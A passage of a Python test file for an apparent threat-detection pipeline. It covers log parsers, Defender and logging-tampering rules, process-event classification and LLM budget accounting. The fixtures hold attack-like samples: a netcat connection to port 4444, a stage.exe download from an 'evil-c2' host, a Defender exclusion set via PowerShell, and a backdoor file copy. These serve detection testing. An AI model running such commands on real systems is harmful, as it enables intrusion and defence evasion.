                                per_scenario_counts={"sc0": {tpl_h: lcnt}},
                                modality_online_df={"sysmon": n_online},
                                per_scenario_modalities={"sc0": {"sysmon"}},
                            )
                            scores[(a_df, b_other, lcnt)] = bl.novelty_score("sc0", tpl_h, local_count=lcnt, source_family="sysmon")
                for a_df in range(4):
                    for b_other in range(6):
                        for l1, l2 in zip((1, 2, 3, 5, 10, 20, 30), (2, 3, 5, 10, 20, 30, 40), strict=False):
                            self.assertGreaterEqual(scores[(a_df, b_other, l1)], scores[(a_df, b_other, l2)])
                        if a_df + 1 < 4:
                            for lcnt in (1, 2, 5, 10, 20):
                                self.assertGreaterEqual(scores[(a_df, b_other, lcnt)], scores[(a_df + 1, b_other, lcnt)])
                        if b_other + 1 < 6:
                            for lcnt in (1, 2, 5, 10, 20):
                                self.assertGreaterEqual(scores[(a_df, b_other, lcnt)], scores[(a_df, b_other + 1, lcnt)])

        self.assertEqual(
            normalize_text(r"%SystemRoot%\\System32\\cmd.exe"),
            normalize_text(r"%SystemRoot%\System32\cmd.exe"),
        )
        self.assertEqual(normalize_text("///etc/passwd"), "/etc/passwd")
        ev_def5001 = _ev("d5001", source_type="win_xml", event_type="WinDef:5001", action="5001")
        tpl_def = build_template_key(ev_def5001)
        self.assertIsNotNone(tpl_def)
        assert tpl_def is not None
        self.assertFalse(tpl_def.startswith("sec:"))

        graph_ip = ScenarioEntityGraph("v19-bare-ip")
        ev_http_bare = _ev(
            "zh1",
            source_type="zeek_http",
            event_type="zeek:http",
            src_ip="10.0.0.5",
            dst_ip="198.51.100.77",
            dst_port="8080",
            domain="198.51.100.77:8080",
        )
        graph_ip.events["zh1"] = ev_http_bare
        graph_ip.ext_ip_total_hits["198.51.100.77"] = 2
        graph_ip._build_ext_entity_stats()
        self.assertNotIn("198.51.100.77", graph_ip.known_infra_ext_ips)
        self.assertTrue(graph_ip.is_rare_ext_ip("198.51.100.77"))

        aud_line = 'type=EXECVE msg=audit(1700000000.123:42): argc=3 a0="nc" a1="198.51.100.5" a2="4444"'
        ev_aud = parse_auditd_record(IndexedRef("aud1", "data/LNX-01/audit.log", 1), {"raw_text": aud_line})
        self.assertEqual(ev_aud.command_line, "nc 198.51.100.5 4444")
        self.assertEqual(decode_audit_hex("ffff"), "ffff")

        xml_url = (
            "<Event><System><Provider Name='Microsoft-Windows-Bits-Client'/><EventID>59</EventID>"
            "<Computer>WKS-01</Computer><TimeCreated SystemTime='2025-01-01T00:00:00Z'/></System>"
            "<EventData><Data Name='url'>http://downloads.evil-c2.example/stage.exe</Data></EventData></Event>"
        )
        ev_url = parse_windows_xml_record(IndexedRef("u1", "data/WKS-01/bits.xml", 1), {"raw_text": xml_url})
        self.assertEqual(ev_url.domain, "downloads.evil-c2.example")
        self.assertEqual(ev_url.dst_ip, "")

        xml_s4_start = (
            "<Event><System><Provider Name='Microsoft-Windows-Sysmon'/><EventID>4</EventID>"
            "<Computer>WKS-01</Computer><TimeCreated SystemTime='2025-01-01T00:00:00Z'/></System>"
            "<EventData><Data Name='State'>Started</Data></EventData></Event>"
        )
        xml_s4_stop = xml_s4_start.replace(">Started<", ">Stopped<")
        ev_s4_start = parse_windows_xml_record(IndexedRef("s4a", "data/WKS-01/sysmon.xml", 1), {"raw_text": xml_s4_start}, source_type="sysmon")
        ev_s4_stop = parse_windows_xml_record(IndexedRef("s4b", "data/WKS-01/sysmon.xml", 2), {"raw_text": xml_s4_stop}, source_type="sysmon")
        self.assertEqual(ev_s4_start.extra.get("State"), "Started")
        self.assertEqual(ev_s4_stop.extra.get("State"), "Stopped")
        self.assertFalse(any(h.rule_id == "IMPAIR_LOGGING_SERVICE" for h in evaluate_universal_rules(ev_s4_start)))
        self.assertTrue(any(h.rule_id == "IMPAIR_LOGGING_SERVICE" and h.score >= 0.90 for h in evaluate_universal_rules(ev_s4_stop)))

        ev_def_msmp = _ev(
            "reg_msmp",
            event_type="Sysmon:13",
            action="13",
            image_path=r"C:\ProgramData\Microsoft\Windows Defender\Platform\MsMpEng.exe",
            target_path=r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Temp",
        )
        ev_def_svc = _ev(
            "reg_svc",
            event_type="Sysmon:13",
            action="13",
            image_path=r"C:\Windows\System32\svchost.exe",
            target_path=r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Temp",
        )
        ev_def_ps = _ev(
            "reg_ps",
            event_type="Sysmon:13",
            action="13",
            image_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            target_path=r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Temp",
        )
        ev_def_s12 = _ev(
            "reg_s12",
            event_type="Sysmon:12",
            action="12",
            image_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            target_path=r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Temp",
        )
        self.assertEqual(evaluate_universal_rules(ev_def_msmp), [])
        self.assertEqual(evaluate_universal_rules(ev_def_svc), [])
        self.assertEqual(evaluate_universal_rules(ev_def_s12), [])
        self.assertTrue(any(h.rule_id == "IMPAIR_DEFENDER_REG_EXCLUSION" for h in evaluate_universal_rules(ev_def_ps)))
        self.assertIn("IMPAIR_DEFENDER_REG_EXCLUSION", BG_SUPPRESSIBLE_RULES)
        self.assertNotIn("IMPAIR_REGISTRY_SECURITY", BG_SUPPRESSIBLE_RULES)

        ev_vmw = _ev(
            "vmw1",
            event_type="Sysmon:10",
            action="10",
            image_path=r"C:\Program Files\App\app.exe",
            target_path=r"C:\Windows\System32\notepad.exe",
            extra={"GrantedAccess": "0x0020"},
        )
        ev_fw = _ev("fw1", source_type="win_security", event_type="WinSec:4946", action="4946", target_path="AllowApp")
        self.assertFalse(any(h.rule_id == "EVASION_PROCESS_VM_WRITE" for h in evaluate_universal_rules(ev_vmw)))
        self.assertFalse(any(h.rule_id == "IMPAIR_FIREWALL_RULE_CHANGE" for h in evaluate_universal_rules(ev_fw)))

        graph_w = ScenarioEntityGraph("v19-cont-drop")
        cont_node = ProcessNode(
            key="wks-01:wsm",
            host="wks-01",
            image=r"C:\Windows\System32\wsmprovhost.exe",
            create_ts=100.0,
            create_ids=["wc1"],
        )
        graph_w.events["wc1"] = _ev("wc1", ts=100.0, image_path=cont_node.image)
        ev_policy = _ev(
            "wp1",
            event_type="Sysmon:11",
            ts=101.0,
            image_path=cont_node.image,
            target_path=r"C:\Users\alice\AppData\Local\Temp\__PSScriptPolicyTest_abcd1234.ps1",
        )
        ev_real_drop = _ev(
            "wd1",
            event_type="Sysmon:11",
            ts=102.0,
            image_path=cont_node.image,
            target_path=r"C:\Users\Public\implant.ps1",
        )
        graph_w.events["wp1"] = ev_policy
        graph_w.events["wd1"] = ev_real_drop
        graph_w.novelty_scores["wp1"] = 0.90
        graph_w.novelty_scores["wd1"] = 0.90
        cont_node.action_ids = ["wp1", "wd1"]
        core_c, amb_c = classify_process_events(graph_w, cont_node, is_container=True)
        self.assertIn("wp1", amb_c)
        self.assertNotIn("wp1", core_c)
        self.assertIn("wd1", core_c)

        graph_hash = ScenarioEntityGraph("v19-no-hash-edge")
        c_h1 = EntityCluster(cluster_id="C001", hosts=["h1"], start_ts=10.0, end_ts=11.0, score=3.0, process_keys=["h1:p1"])
        c_h2 = EntityCluster(cluster_id="C002", hosts=["h2"], start_ts=12.0, end_ts=13.0, score=3.0, process_keys=["h2:p2"])
        graph_hash.clusters = [c_h1, c_h2]
        build_cross_cluster_links(graph_hash)
        self.assertFalse(hasattr(graph_hash, "proc_hashes_to_pkeys"))
        self.assertFalse(any(lk.get("type") == "shared_malware_hash" for lk in graph_hash.cross_cluster_links))

    def test_budget_uncommitted_pool_runner_and_simulator(self) -> None:
        bt = BudgetTracker(
            max_budget_cny=20.0,
            effective_budget_override=18.80,
            hard_fuse_cny=19.50,
            total_time_limit_seconds=3300.0,
        )
        bt._usage.spent_cny = 14.0
        bt._usage.reserved_cny = 4.2
        bt._scenario_spent["sc1"] = 0.5
        bt._scenario_spent["sc2"] = 0.5
        active_allocs = {"sc1": 1.0, "sc2": 1.0}
        # The 0.60 not reserved is still owed to the running scenarios.
        pool_tail = bt.compute_uncommitted_pool(active_allocs, unstarted_scenarios=1, scenario_workers=3)
        self.assertEqual(pool_tail, 0.0)
        alloc = bt.allocate_scenario_budget(1, available_pool_cny=pool_tail, scenario_workers=3)
        self.assertEqual(alloc, 0.0)
        bt.release(0.5)
        self.assertAlmostEqual(bt.compute_uncommitted_pool(active_allocs, unstarted_scenarios=1, scenario_workers=3), 0.1)
        self.assertAlmostEqual(bt.allocate_scenario_budget(1, active_allocs=active_allocs, scenario_workers=3), 0.1)

        graph = ScenarioEntityGraph("v19-lock")
        st = _make_state(graph, [], rem_budget=0.50)
        taken: list[float] = []
        t_lock = threading.Lock()

        def _worker() -> None:
            got = st.reserve_up_to(0.20)
            with t_lock:
                taken.append(got)

        threads = [threading.Thread(target=_worker) for _ in range(8)]
        for t in threads:
            t.start()
        for t in threads:
            t.join()
        self.assertAlmostEqual(sum(taken), 0.50, places=6)
        self.assertAlmostEqual(st.remaining_budget(), 0.0, places=6)

        cfg_default = PipelineConfig.load(environ={})
        self.assertEqual(cfg_default.effective_max_budget_cny(3), 3.0)
        self.assertEqual(cfg_default.effective_max_budget_cny(21), 20.0)
        self.assertEqual(cfg_default.effective_budget_bounds(3), (3.0, 2.76, 2.925))
        self.assertEqual(cfg_default.effective_budget_bounds(21), (20.0, 18.80, 19.50))
        cfg_explicit = PipelineConfig.load(environ={"AGENT_BUDGET_CNY": "8.0"})
        self.assertTrue(cfg_explicit.budget_explicit)
        self.assertEqual(cfg_explicit.effective_max_budget_cny(3), 3.0)
        self.assertEqual(cfg_explicit.effective_max_budget_cny(21), 8.0)

        tmp_dir = Path.cwd() / ".audit_v19_sim_unit_tmp"
        if tmp_dir.exists():
            shutil.rmtree(tmp_dir)
        tmp_dir.mkdir(parents=True, exist_ok=True)
        try:
            log_p = tmp_dir / "sim.log"
            log_p.write_text(
                "\n".join(
                    [
                        "12:00:01 [INFO] aptagent.llm: LLM ok: role=triage model=deepseek-v4.1-flash effort=low pt=10000 ct=400 r_chars=0 c_chars=300 dt=1.0s cost=0.0206",
                        "12:00:02 [INFO] aptagent.llm: LLM ok: role=triage model=deepseek-v4.1-flash effort=none pt=10000 ct=200 r_chars=0 c_chars=300 dt=1.0s cost=0.0206",
                        "12:00:02 [INFO] aptagent.llm: LLM ok: role=triage model=deepseek-v4.1-flash effort=none pt=10000 ct=200 r_chars=0 c_chars=300 dt=1.0s cost=0.0206",
                        "12:00:02 [INFO] aptagent.llm: LLM ok: role=triage model=deepseek-v4.1-flash effort=none pt=10000 ct=200 r_chars=0 c_chars=300 dt=1.0s cost=0.0206",
                        "12:00:03 [INFO] aptagent.llm: LLM ok: role=blindspot_audit model=glm-5.3 effort=low pt=10000 ct=500 r_chars=0 c_chars=400 dt=2.0s cost=0.0800",
                        "12:00:04 [INFO] aptagent.llm: LLM ok: role=adjudicator_tiebreak_repair model=deepseek-v4.1-flash effort=none pt=10000 ct=300 r_chars=0 c_chars=200 dt=1.0s cost=0.0209",
                        "12:00:05 [WARNING] aptagent.llm: LLM call timed out (role=adjudicator_tiebreak, model=deepseek-v4.1-flash, charged=0.0500, err=TimeoutError: read)",
                    ]
                ),
                encoding="utf-8",
            )
            sim = simulate_log_to_five_model_platform([log_p], num_scenarios=1)
            sim_calls = sim["simulated_5model_calls"]
            assert isinstance(sim_calls, dict)
            self.assertEqual(sim_calls.get("deepseek-v4.1-flash"), 4)
            self.assertEqual(sim_calls.get("hy4-flash"), 1)
            self.assertEqual(sim_calls.get("glm-5.3-flash"), 1)
            self.assertIsNone(sim_calls.get("hy4"))
            self.assertEqual(sim_calls.get("hy4:timeout"), 1)

            expected_triage_ds0 = estimate_cost_cny("deepseek-v4.1-flash", 10000, 400)
            expected_triage_ds1 = estimate_cost_cny("deepseek-v4.1-flash", 10000, 200)
            expected_triage_hy4f = estimate_cost_cny("hy4-flash", 10000, 900)
            expected_triage_glmf = estimate_cost_cny("glm-5.3-flash", 10000, 900)
            expected_bs_ds = estimate_cost_cny("deepseek-v4.1-flash", 10000, 500)
            expected_rep_ds = estimate_cost_cny("deepseek-v4.1-flash", 10000, 300)
            expected_to_hy4 = _scale_timeout_cost(0.05, "deepseek-v4.1-flash", "hy4")
            expected_total = (
                expected_triage_ds0
                + expected_triage_ds1
                + expected_triage_hy4f
                + expected_triage_glmf
                + expected_bs_ds
                + expected_rep_ds
                + expected_to_hy4
            )
            self.assertAlmostEqual(float(sim["simulated_5model_cost_cny"]), round(expected_total, 4), places=4)
            self.assertAlmostEqual(float(sim["timeout_cost_cny"]), round(expected_to_hy4, 4), places=4)
        finally:
            if tmp_dir.exists():
                shutil.rmtree(tmp_dir)

    def test_review_hardening_causal_lock_structured_none_and_ecar_logon(self) -> None:
        from submission_agent.parsers.ecar import parse_ecar_record
        from submission_agent.schema import IndexedRef

        res_none = validate_role_output(
            "adjudicator",
            {"action": "finalize", "verdict": "attack", "confirmed_clusters": []},
            valid_clusters=None,
        )
        self.assertFalse(res_none.ok)

        ref = IndexedRef(physical_id="ecar-lid-1", filepath="data/WKS01/ecar.json", linenumber=1)
        ecar_ev = parse_ecar_record(
            ref,
            {
                "hostname": "WKS01",
                "object": "PROCESS",
                "action": "CREATE",
                "pid": 1234,
                "properties": {"image_path": "C:\\Windows\\System32\\cmd.exe", "logon_id": "0x000003E7"},
            },
        )
        self.assertEqual(ecar_ev.logon_id, "0x3e7")

        g = ScenarioEntityGraph("v19-causal-lock")
        ev_c1 = NormalizedEvent(
            physical_id="cl-c1",
            filepath="ecar.json",
            linenumber=1,
            source_type="ecar",
            host="web-01",
            timestamp=100.0,
            event_type="eCAR:PROCESS:CREATE",
            action="CREATE",
            image_path="C:\\Windows\\System32\\cmd.exe",
            command_line='cmd.exe /c copy payload.pri C:\\Windows\\SystemResources\\backdoor.pri',
            pid="200",
        )
        ev_w1 = NormalizedEvent(
            physical_id="cl-w1",
            filepath="ecar.json",
            linenumber=2,
            source_type="ecar",
            host="web-01",
            timestamp=101.0,
            event_type="eCAR:FILE:CREATE",
            action="CREATE",
            image_path="C:\\Windows\\System32\\cmd.exe",
            target_path="C:\\Windows\\SystemResources\\backdoor.pri",
            pid="200",
        )
        ev_c2 = NormalizedEvent(
            physical_id="cl-c2",
            filepath="ecar.json",
            linenumber=3,
            source_type="ecar",
            host="web-01",
            timestamp=102.0,
            event_type="eCAR:PROCESS:CREATE",
            action="CREATE",
            image_path="C:\\Windows\\ADFS\\ServiceHost.exe",
            pid="300",
        )
        ev_r2 = NormalizedEvent(
            physical_id="cl-r2",
            filepath="ecar.json",
            linenumber=4,
            source_type="ecar",
            host="web-01",
            timestamp=103.0,
            event_type="eCAR:FILE:READ",
            action="READ",
            image_path="C:\\Windows\\ADFS\\ServiceHost.exe",
            target_path="C:\\Windows\\SystemResources\\backdoor.pri",
            pid="300",
        )
        for ev in (ev_c1, ev_w1, ev_c2, ev_r2):
            g.events[ev.physical_id] = ev
        n_prod = ProcessNode(
            key="web-01:p200",
            host="web-01",
            pid="200",
            image=ev_c1.image_path,
            command_line=ev_c1.command_line,
            create_ts=100.0,
            create_ids=["cl-c1"],
            action_ids=["cl-w1"],
        )
        n_cons = ProcessNode(
            key="web-01:p300",
            host="web-01",
            pid="300",
            image=ev_c2.image_path,
            create_ts=102.0,
            create_ids=["cl-c2"],
            action_ids=["cl-r2"],
            has_novel_image=True,
        )
        g.procs[n_prod.key] = n_prod
        g.procs[n_cons.key] = n_cons
        cluster = EntityCluster(
            cluster_id="C001",
            hosts=["web-01"],
            start_ts=100.0,
            end_ts=103.0,
            process_keys=[n_prod.key, n_cons.key],
            event_ids=["cl-c1", "cl-w1", "cl-c2", "cl-r2"],
            core_witness_ids=["cl-c1", "cl-w1", "cl-c2", "cl-r2"],
            has_novel_image=True,
            score=5.0,
        )
        g.clusters = [cluster]
        g.cluster_by_id["C001"] = cluster
        basket = EvidenceBasket(g)
        tb = ForensicToolbox(g, basket)
        msgs, _ = build_adjudicator_bundle(
            graph=g,
            basket=basket,
            confirmed_clusters=[cluster],
            extra_pids=[],
            excluded_pids=set(),
            attack_summary="",
            pid_to_clusters=tb.pid_to_clusters,
            proposal_cids={"C001"},
        )
        body = msgs[1]["content"]
        self.assertNotIn("causal=file->", body)
        rows = {line.split(" | ", 1)[0]: line for line in body.splitlines() if " | eCAR:FILE:" in line}
        for ev in (ev_w1, ev_r2):
            row = rows[basket.pid_to_alias[ev.physical_id]]
            self.assertIn(f"| {ev.event_type} |", row)
            self.assertIn(f"target={ev.target_path}", row)
            self.assertIn(f"pid={ev.pid}", row)

        ps_node = ProcessNode(
            key="web-01:ps1",
            host="web-01",
            pid="400",
            image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            create_ts=200.0,
            rule_hits=[
                CandidateHit(
                    physical_id="ps-c1",
                    detector="universal",
                    rule_id="EXEC_PS_ENCODED",
                    score=0.90,
                    tactics=("TA0002",),
                    reason="ps",
                )
            ],
        )
        ev_ps_c = NormalizedEvent(
            physical_id="ps-c1",
            filepath="sysmon.xml",
            linenumber=1,
            source_type="sysmon",
            host="web-01",
            timestamp=200.0,
            event_type="Sysmon:1",
            action="1",
            image_path=ps_node.image,
        )
        ev_ps_rpc = NormalizedEvent(
            physical_id="ps-m1",
            filepath="sysmon.xml",
            linenumber=2,
            source_type="sysmon",
            host="web-01",
            timestamp=200.1,
            event_type="Sysmon:7",
            action="7",
            image_path=ps_node.image,
            target_path="C:\\Windows\\System32\\rpcrt4.dll",
        )
        ev_ps_clr = NormalizedEvent(
            physical_id="ps-m2",
            filepath="sysmon.xml",
            linenumber=3,
            source_type="sysmon",
            host="web-01",
            timestamp=200.2,
            event_type="Sysmon:7",
            action="7",
            image_path=ps_node.image,
            target_path="C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\clr.dll",
        )
        for ev in (ev_ps_c, ev_ps_rpc, ev_ps_clr):
            g.events[ev.physical_id] = ev
        g.rule_hits_by_id["ps-c1"] = list(ps_node.rule_hits)
        ps_node.create_ids = ["ps-c1"]
        ps_node.module_events = [ev_ps_rpc, ev_ps_clr]
        core_ps, amb_ps = classify_process_events(g, ps_node, is_container=False)
        self.assertIn("ps-c1", core_ps)
        self.assertIn("ps-m1", core_ps)
        self.assertIn("ps-m2", core_ps)
        self.assertEqual(amb_ps, [])

        extra_sys_mods = []
        for idx in range(11):
            ev_extra = NormalizedEvent(
                physical_id=f"ps-sys-{idx}",
                filepath="sysmon.xml",
                linenumber=10 + idx,
                source_type="sysmon",
                host="web-01",
                timestamp=200.5 + idx * 0.1,
                event_type="Sysmon:7",
                action="7",
                image_path=ps_node.image,
                target_path=f"C:\\Windows\\System32\\sysmod_{idx}.dll",
            )
            g.events[ev_extra.physical_id] = ev_extra
            extra_sys_mods.append(ev_extra)
        ps_node.module_events = [ev_ps_rpc, ev_ps_clr, *extra_sys_mods]
        core_ps_many, amb_ps_many = classify_process_events(g, ps_node, is_container=False)
        self.assertIn("ps-c1", core_ps_many)
        self.assertIn("ps-m1", amb_ps_many)
        self.assertIn("ps-m2", amb_ps_many)


if __name__ == "__main__":
    unittest.main()
